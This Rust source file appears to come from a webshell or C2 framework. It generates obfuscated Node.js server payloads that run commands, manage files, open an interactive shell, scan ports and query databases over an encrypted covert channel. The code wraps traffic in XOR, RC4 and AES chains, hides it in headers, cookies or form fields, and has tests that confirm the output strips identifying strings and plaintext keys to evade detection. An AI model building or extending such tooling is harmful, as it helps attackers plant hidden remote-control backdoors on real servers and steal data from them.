//! Self-developed Node.js payload generator (single-file CommonJS module).
//!
//! Generates a `.js` payload from a C2 traffic profile (or raw chain spec) that
//! implements the WSNP v1 JSON protocol with the basic Node.js management modules
//! (`info`, `cmdexec`, `filemanager`, `taskmanager`, `interactive_shell`,
//! `portscan`, `database`, `zip`) and the common chain steps
//! (`xor`, `rc4`, `base64`, `hex`, `url`, `gzip`, `json`, `form`, `aes128`, `aes256`).
//! Post-exploitation modules and image/PDF stego steps are intentionally not supported.

use base64::Engine as _;
use std::collections::HashSet;

use serde_json::{json, Value};

use ws_core::{Result, WsError};
use ws_traffic::{C2Profile, ChainStep, RequestCarrierKind};

use crate::generator::GenerateOutput;
use crate::template::{render_template, Vars};
use crate::wsnext_c2::{
    build_profile_inputs, build_simple_inputs, split_bytes_token, split_str_token, C2Inputs,
};

const PAYLOAD_TEMPLATE: &str = include_str!("../../../assets/templates/wsnext/nodejs/payload.tpl");
const CHANNEL_TOKEN: &str = "@@@CHANNEL";

fn supported_step(step: ChainStep) -> bool {
    matches!(
        step,
        ChainStep::Raw
            | ChainStep::Xor
            | ChainStep::Rc4
            | ChainStep::Base64
            | ChainStep::Hex
            | ChainStep::Url
            | ChainStep::Gzip
            | ChainStep::Json
            | ChainStep::Form
            | ChainStep::Aes128
            | ChainStep::Aes256
    )
}

/// Chain steps supported by the Node.js payload template.
pub const NODEJS_SUPPORTED_STEPS: &[&str] = &[
    "raw", "xor", "rc4", "base64", "hex", "url", "gzip", "json", "form", "aes128", "aes256",
];

/// Return unsupported chain steps used by this C2 profile (request + response),
/// preserving chain order and deduplicating names.
pub fn nodejs_profile_unsupported_steps(profile: &C2Profile) -> Vec<&'static str> {
    let mut out: Vec<&'static str> = Vec::new();
    for step in profile
        .request_chain
        .iter()
        .chain(profile.response_chain.iter())
    {
        if !supported_step(*step) {
            let name = step.as_str();
            if !out.contains(&name) {
                out.push(name);
            }
        }
    }
    out
}

/// Whether a C2 profile can be used to generate a Node.js payload.
pub fn nodejs_profile_supported(profile: &C2Profile) -> bool {
    nodejs_profile_unsupported_steps(profile).is_empty()
}

fn check_steps(steps: &[ChainStep], side: &str) -> Result<()> {
    for step in steps {
        if !supported_step(*step) {
            return Err(WsError::Generator(format!(
                "nodejs payload does not support chain step '{}' in {} chain (supported: xor, rc4, base64, hex, url, gzip, json, form, aes128, aes256)",
                step.as_str(),
                side
            )));
        }
    }
    Ok(())
}

fn find_sub(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() || haystack.len() < needle.len() {
        return None;
    }
    haystack.windows(needle.len()).position(|w| w == needle)
}

fn b64(data: &[u8]) -> String {
    base64::engine::general_purpose::STANDARD.encode(data)
}

fn build_config(inputs: &C2Inputs) -> Result<(Value, Vec<&'static str>, Vec<&'static str>)> {
    check_steps(&inputs.req_steps, "request")?;
    check_steps(&inputs.resp_steps, "response")?;

    // Server request decryption order is the reverse of the client encryption chain.
    let req_steps: Vec<&'static str> = inputs
        .req_steps
        .iter()
        .rev()
        .filter(|s| !matches!(s, ChainStep::Raw))
        .map(|s| s.as_str())
        .collect();
    let resp_steps: Vec<&'static str> = inputs
        .resp_steps
        .iter()
        .filter(|s| !matches!(s, ChainStep::Raw))
        .map(|s| s.as_str())
        .collect();

    let carrier = &inputs.carrier;
    let template = if carrier.template.is_empty() {
        CHANNEL_TOKEN.to_string()
    } else {
        carrier.template.clone()
    };
    let (pre, suf) = match carrier.kind {
        RequestCarrierKind::RawBody => split_bytes_token(template.as_bytes()),
        _ => {
            let (a, b) = split_str_token(&template);
            (a.into_bytes(), b.into_bytes())
        }
    };
    let carrier_kind = match carrier.kind {
        RequestCarrierKind::RawBody => "raw",
        RequestCarrierKind::FormParam => "form",
        RequestCarrierKind::UrlParam => "url",
        RequestCarrierKind::QueryRaw => "query",
        RequestCarrierKind::Header => "header",
        RequestCarrierKind::Cookie => "cookie",
    };

    let token = CHANNEL_TOKEN.as_bytes();
    let (prefix, suffix) = match inputs.spec.response_channel {
        ws_traffic::ResponseChannelKind::Body => {
            let pos = find_sub(&inputs.spec.response_body, token).ok_or_else(|| {
                WsError::Generator(
                    "C2 profile responseBody must contain @@@CHANNEL for the body response channel"
                        .to_string(),
                )
            })?;
            let mut prefix = inputs.spec.response_body_start.clone();
            prefix.extend_from_slice(&inputs.spec.response_body[..pos]);
            let mut suffix = inputs.spec.response_body[pos + token.len()..].to_vec();
            suffix.extend_from_slice(&inputs.spec.response_body_end);
            (prefix, suffix)
        }
        _ => (Vec::new(), Vec::new()),
    };
    let (resp_channel, resp_name) = match &inputs.spec.response_channel {
        ws_traffic::ResponseChannelKind::Body => ("body", String::new()),
        ws_traffic::ResponseChannelKind::Header(name) => ("header", name.clone()),
        ws_traffic::ResponseChannelKind::Cookie(name) => ("cookie", name.clone()),
    };
    let channel_header = match &inputs.spec.response_channel {
        ws_traffic::ResponseChannelKind::Header(name) => Some(name.as_str()),
        _ => None,
    };
    let channel_cookie = match &inputs.spec.response_channel {
        ws_traffic::ResponseChannelKind::Cookie(name) => Some(name.as_str()),
        _ => None,
    };
    let headers: Vec<Value> = inputs
        .spec
        .response_headers
        .iter()
        .filter(|(k, v)| {
            !channel_header.is_some_and(|n| n.eq_ignore_ascii_case(k)) && !v.contains(CHANNEL_TOKEN)
        })
        .map(|(k, v)| json!([k, v]))
        .collect();
    let cookies: Vec<Value> = inputs
        .spec
        .response_cookies
        .iter()
        .filter(|(k, v)| {
            !channel_cookie.is_some_and(|n| n.eq_ignore_ascii_case(k)) && !v.contains(CHANNEL_TOKEN)
        })
        .map(|(k, v)| json!([k, v]))
        .collect();

    let uses = |step: ChainStep| {
        inputs
            .req_steps
            .iter()
            .chain(inputs.resp_steps.iter())
            .any(|s| *s == step)
    };
    let mut keys = serde_json::Map::new();
    if uses(ChainStep::Xor) {
        keys.insert("xor".into(), json!(b64(&inputs.keys.xor_key)));
    }
    if uses(ChainStep::Rc4) {
        keys.insert("rc4".into(), json!(b64(&inputs.keys.rc4_key)));
    }
    if uses(ChainStep::Aes128) {
        keys.insert("aes128".into(), json!(b64(&inputs.keys.aes128_key)));
    }
    if uses(ChainStep::Aes256) {
        keys.insert("aes256".into(), json!(b64(&inputs.keys.aes256_key)));
        keys.insert("aes256Iv".into(), json!(b64(&inputs.keys.aes256_iv)));
    }

    Ok((
        json!({
            "bindKey": b64(inputs.keys.bind_key.as_bytes()),
            "reqSteps": req_steps,
            "respSteps": resp_steps,
            "keys": Value::Object(keys),
            "carrier": {
                "kind": carrier_kind,
                "name": carrier.name,
                "pre": b64(&pre),
                "suf": b64(&suf),
            },
            "stripStart": inputs.spec.request_channel_start.len(),
            "stripEnd": inputs.spec.request_channel_end.len(),
            "response": {
                "channel": resp_channel,
                "name": resp_name,
                "prefix": b64(&prefix),
                "suffix": b64(&suffix),
                "wrapStart": b64(&inputs.spec.response_channel_start),
                "wrapEnd": b64(&inputs.spec.response_channel_end),
                "headers": headers,
                "cookies": cookies,
                "code": inputs.spec.response_code,
            },
        }),
        req_steps,
        resp_steps,
    ))
}

const XOR_BUF_JS: &str = r#"function xorBuf(data, key) {
  if (!key || key.length === 0) return null;
  const out = Buffer.allocUnsafe(data.length);
  for (let i = 0; i < data.length; i++) out[i] = data[i] ^ key[(i + 1) % key.length];
  return out;
}

"#;

const RC4_BUF_JS: &str = r#"function rc4Buf(data, key) {
  if (!key || key.length === 0) return null;
  const s = new Array(256);
  for (let i = 0; i < 256; i++) s[i] = i;
  let j = 0;
  for (let i = 0; i < 256; i++) {
    j = (j + s[i] + key[i % key.length]) & 0xff;
    const t = s[i]; s[i] = s[j]; s[j] = t;
  }
  const out = Buffer.allocUnsafe(data.length);
  let i = 0; j = 0;
  for (let n = 0; n < data.length; n++) {
    i = (i + 1) & 0xff;
    j = (j + s[i]) & 0xff;
    const t = s[i]; s[i] = s[j]; s[j] = t;
    out[n] = data[n] ^ s[(s[i] + s[j]) & 0xff];
  }
  return out;
}

"#;

const JAVA_URL_ENCODE_JS: &str = r#"function javaUrlEncode(data) {
  let out = '';
  for (let i = 0; i < data.length; i++) {
    const b = data[i];
    if ((b >= 0x61 && b <= 0x7a) || (b >= 0x41 && b <= 0x5a) || (b >= 0x30 && b <= 0x39) ||
      b === 0x2e || b === 0x2d || b === 0x2a || b === 0x5f) {
      out += String.fromCharCode(b);
    } else if (b === 0x20) {
      out += '+';
    } else {
      out += '%' + (b < 16 ? '0' : '') + b.toString(16).toUpperCase();
    }
  }
  return out;
}

"#;

const JAVA_URL_DECODE_JS: &str = r#"function javaUrlDecode(data) {
  const out = [];
  for (let i = 0; i < data.length; i++) {
    const b = data[i];
    if (b === 0x2b) { out.push(0x20); continue; }
    if (b === 0x25 && i + 2 < data.length) {
      const hi = hexVal(data[i + 1]);
      const lo = hexVal(data[i + 2]);
      if (hi >= 0 && lo >= 0) {
        out.push((hi << 4) | lo);
        i += 2;
        continue;
      }
    }
    out.push(b);
  }
  return Buffer.from(out);
}

"#;

const HEX_DECODE_JS: &str = r#"function hexDecode(data) {
  const out = [];
  let hi = -1;
  for (let i = 0; i < data.length; i++) {
    const d = hexVal(data[i]);
    if (d < 0) continue;
    if (hi < 0) hi = d;
    else { out.push((hi << 4) | d); hi = -1; }
  }
  return Buffer.from(out);
}

"#;

const AES128_JS: &str = r#"function aes128(data, encrypt) {
  if (KEYS.aes128.length !== 16) return null;
  try {
    const c = encrypt
      ? crypto.createCipheriv('aes-128-ecb', KEYS.aes128, null)
      : crypto.createDecipheriv('aes-128-ecb', KEYS.aes128, null);
    c.setAutoPadding(true);
    return Buffer.concat([c.update(data), c.final()]);
  } catch (e) { return null; }
}

"#;

const AES256_JS: &str = r#"function aes256(data, encrypt) {
  if (KEYS.aes256.length !== 32 || KEYS.aes256Iv.length !== 16) return null;
  try {
    const c = encrypt
      ? crypto.createCipheriv('aes-256-cbc', KEYS.aes256, KEYS.aes256Iv)
      : crypto.createDecipheriv('aes-256-cbc', KEYS.aes256, KEYS.aes256Iv);
    c.setAutoPadding(true);
    return Buffer.concat([c.update(data), c.final()]);
  } catch (e) { return null; }
}

"#;

fn build_keys_expr(decode: &[&str], encode: &[&str]) -> String {
    let uses = |name: &str| decode.contains(&name) || encode.contains(&name);
    let mut parts: Vec<&str> = Vec::new();
    if uses("xor") {
        parts.push("xor: keyBuf(CFG.keys.xor)");
    }
    if uses("rc4") {
        parts.push("rc4: keyBuf(CFG.keys.rc4)");
    }
    if uses("aes128") {
        parts.push("aes128: keyBuf(CFG.keys.aes128)");
    }
    if uses("aes256") {
        parts.push("aes256: keyBuf(CFG.keys.aes256)");
        parts.push("aes256Iv: keyBuf(CFG.keys.aes256Iv)");
    }
    if parts.is_empty() {
        "{}".to_string()
    } else {
        format!("{{ {} }}", parts.join(", "))
    }
}

fn build_chain_helpers(decode: &[&str], encode: &[&str]) -> String {
    let uses = |name: &str| decode.contains(&name) || encode.contains(&name);
    let mut out = String::new();
    if uses("xor") {
        out.push_str(XOR_BUF_JS);
    }
    if uses("rc4") {
        out.push_str(RC4_BUF_JS);
    }
    if decode.contains(&"url") {
        out.push_str(JAVA_URL_DECODE_JS);
    }
    if encode.contains(&"url") {
        out.push_str(JAVA_URL_ENCODE_JS);
    }
    if decode.contains(&"hex") {
        out.push_str(HEX_DECODE_JS);
    }
    if uses("aes128") || uses("aes256") {
        out.push_str(
            "const crypto = require('crypto');

",
        );
    }
    if uses("aes128") {
        out.push_str(AES128_JS);
    }
    if uses("aes256") {
        out.push_str(AES256_JS);
    }
    out
}

fn decode_case(step: &str) -> Option<&'static str> {
    Some(match step {
        "xor" => "      case 'xor': return xorBuf(Buffer.from(data), KEYS.xor);
",
        "rc4" => "      case 'rc4': return rc4Buf(Buffer.from(data), KEYS.rc4);
",
        "base64" => "      case 'base64': return Buffer.from(data.toString('latin1').replace(/\\s+/g, ''), 'base64');
",
        "hex" => "      case 'hex': return hexDecode(data);
",
        "url" => "      case 'url': return javaUrlDecode(data);
",
        "gzip" => "      case 'gzip': return zlib.gunzipSync(data);
",
        "json" => "      case 'json': {
        const obj = JSON.parse(data.toString('utf8'));
        const v = obj[BIND_KEY];
        return v === undefined || v === null ? null : Buffer.from(String(v), 'utf8');
      }
",
        "form" => "      case 'form': {
        const text = data.toString('utf8').trim();
        const eq = text.indexOf('=');
        const raw = eq >= 0 ? Buffer.from(text.slice(eq + 1), 'utf8') : Buffer.from(text, 'utf8');
        return percentDecode(raw);
      }
",
        "aes128" => "      case 'aes128': return aes128(data, false);
",
        "aes256" => "      case 'aes256': return aes256(data, false);
",
        _ => return None,
    })
}

fn encode_case(step: &str) -> Option<&'static str> {
    Some(match step {
        "xor" => {
            "      case 'xor': return xorBuf(Buffer.from(data), KEYS.xor);
"
        }
        "rc4" => {
            "      case 'rc4': return rc4Buf(Buffer.from(data), KEYS.rc4);
"
        }
        "base64" => {
            "      case 'base64': return Buffer.from(data.toString('base64'), 'latin1');
"
        }
        "hex" => {
            "      case 'hex': return Buffer.from(data.toString('hex'), 'latin1');
"
        }
        "url" => {
            "      case 'url': return Buffer.from(javaUrlEncode(data), 'latin1');
"
        }
        "gzip" => {
            "      case 'gzip': return zlib.gzipSync(data);
"
        }
        "json" => {
            "      case 'json': {
        const obj = {};
        obj[BIND_KEY] = data.toString('utf8');
        return Buffer.from(JSON.stringify(obj), 'utf8');
      }
"
        }
        "form" => {
            "      case 'form': {
        const text = percentEncode(Buffer.from(BIND_KEY, 'utf8')) + '=' + percentEncode(data);
        return Buffer.from(text, 'utf8');
      }
"
        }
        "aes128" => {
            "      case 'aes128': return aes128(data, true);
"
        }
        "aes256" => {
            "      case 'aes256': return aes256(data, true);
"
        }
        _ => return None,
    })
}

fn build_cases(steps: &[&'static str], encode: bool) -> String {
    let mut seen = HashSet::new();
    let mut out = String::new();
    for step in steps {
        if !seen.insert(*step) {
            continue;
        }
        let snippet = if encode {
            encode_case(step)
        } else {
            decode_case(step)
        };
        if let Some(snippet) = snippet {
            out.push_str(snippet);
        }
    }
    out
}

#[allow(clippy::too_many_arguments)]
pub fn render_nodejs_payload(
    profile: Option<&C2Profile>,
    req_chain: &str,
    resp_chain: &str,
    user_key: &str,
    user_bind_key: &str,
    filename: Option<&str>,
) -> Result<GenerateOutput> {
    if let Some(p) = profile {
        let unsupported = nodejs_profile_unsupported_steps(p);
        if !unsupported.is_empty() {
            return Err(WsError::Generator(format!(
                "nodejs payload does not support chain step(s) in c2 profile '{}': {} (supported: {})",
                p.name,
                unsupported.join(", "),
                NODEJS_SUPPORTED_STEPS.join(", ")
            )));
        }
    }
    let inputs = if let Some(p) = profile {
        build_profile_inputs(p, user_key, user_bind_key)?
    } else {
        build_simple_inputs(req_chain, resp_chain, user_key, user_bind_key)?
    };
    let (config, req_steps, resp_steps) = build_config(&inputs)?;
    let mut vars = Vars::new();
    vars.insert("config", config.to_string());
    vars.insert("keys", build_keys_expr(&req_steps, &resp_steps));
    vars.insert("chainHelpers", build_chain_helpers(&req_steps, &resp_steps));
    vars.insert("decodeCases", build_cases(&req_steps, false));
    vars.insert("encodeCases", build_cases(&resp_steps, true));
    let rendered = render_template(PAYLOAD_TEMPLATE, &vars);
    let out_name = filename
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .map(str::to_string)
        .unwrap_or_else(|| "server.js".to_string());
    debug_assert!(rendered.contains("const CFG = {"));
    Ok(GenerateOutput {
        bytes: rendered.into_bytes(),
        filename: out_name,
        warnings: Vec::new(),
        info: Vec::new(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cfg_of(out: &GenerateOutput) -> Value {
        let text = String::from_utf8(out.bytes.clone()).unwrap();
        let line = text
            .lines()
            .find(|l| l.starts_with("const CFG = "))
            .expect("config line");
        let json = line
            .trim_start_matches("const CFG = ")
            .trim_end_matches(';');
        serde_json::from_str(json).unwrap()
    }

    #[test]
    fn simple_chain_hides_secrets_and_reverses_request_steps() {
        let out = render_nodejs_payload(
            None,
            "xor->base64",
            "base64->xor",
            "secret123",
            "bind123",
            Some("srv.js"),
        )
        .unwrap();
        assert_eq!(out.filename, "srv.js");
        let text = String::from_utf8(out.bytes.clone()).unwrap();
        assert!(!text.to_ascii_lowercase().contains("wsnext"));
        assert!(!text.contains("secret123"));
        assert!(!text.contains("bind123"));
        assert!(text.contains("function loadModule"));
        assert!(!text.contains("tasklist"));
        assert!(!text.contains("node:sqlite"));
        // Only chain steps actually used by this payload are generated.
        assert!(text.contains("function xorBuf"));
        assert!(!text.contains("function rc4Buf"));
        assert!(!text.contains("function aes128"));
        assert!(!text.contains("javaUrlEncode"));
        assert!(!text.contains("hexDecode"));
        let cfg = cfg_of(&out);
        assert_eq!(cfg["keys"].as_object().map(|m| m.len()), Some(1));
        assert_eq!(cfg["reqSteps"], json!(["base64", "xor"]));
        assert_eq!(cfg["respSteps"], json!(["base64", "xor"]));
        assert_eq!(cfg["carrier"]["kind"], json!("raw"));
    }

    #[test]
    fn profile_and_unsupported_step_handling() {
        let yaml = "name: node_profile\n\
requestEncryptionChain: \"xor->gzip->base64->json\"\n\
responseDecryptionChain: \"xor->gzip->base64->json\"\n\
staticVars:\n  xorKey: \"supersecretkey01\"\n  bindKey: \"hiddenfield\"\n\
request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n\
response:\n  responseCode: 200\n  responseBody: \"@@@CHANNEL\"\n";
        let profile = C2Profile::parse("node_profile", yaml).unwrap();
        let out = render_nodejs_payload(Some(&profile), "", "", "u", "p", None).unwrap();
        let text = String::from_utf8(out.bytes.clone()).unwrap();
        assert!(!text.to_ascii_lowercase().contains("wsnext"));
        assert!(!text.contains("supersecretkey01"));
        assert!(!text.contains("hiddenfield"));
        let cfg = cfg_of(&out);
        assert_eq!(cfg["reqSteps"], json!(["json", "base64", "gzip", "xor"]));
        assert_eq!(cfg["respSteps"], json!(["xor", "gzip", "base64", "json"]));

        let png = C2Profile::parse(
            "png",
            "name: png\nrequestEncryptionChain: \"xor->pngidat\"\n\
responseDecryptionChain: \"xor\"\nstaticVars:\n  xorKey: \"0123456789abcdef\"\n\
request:\n  requestMethod: POST\n  requestBody: \"@@@CHANNEL\"\n\
response:\n  responseBody: \"@@@CHANNEL\"\n",
        )
        .unwrap();
        assert!(!nodejs_profile_supported(&png));
        assert_eq!(nodejs_profile_unsupported_steps(&png), vec!["pngidat"]);
        let err = render_nodejs_payload(Some(&png), "", "", "", "", None).unwrap_err();
        let msg = err.to_string();
        assert!(msg.contains("does not support chain step"));
        assert!(msg.contains("pngidat"));
        assert!(nodejs_profile_supported(&profile));
        assert!(nodejs_profile_unsupported_steps(&profile).is_empty());
    }
}
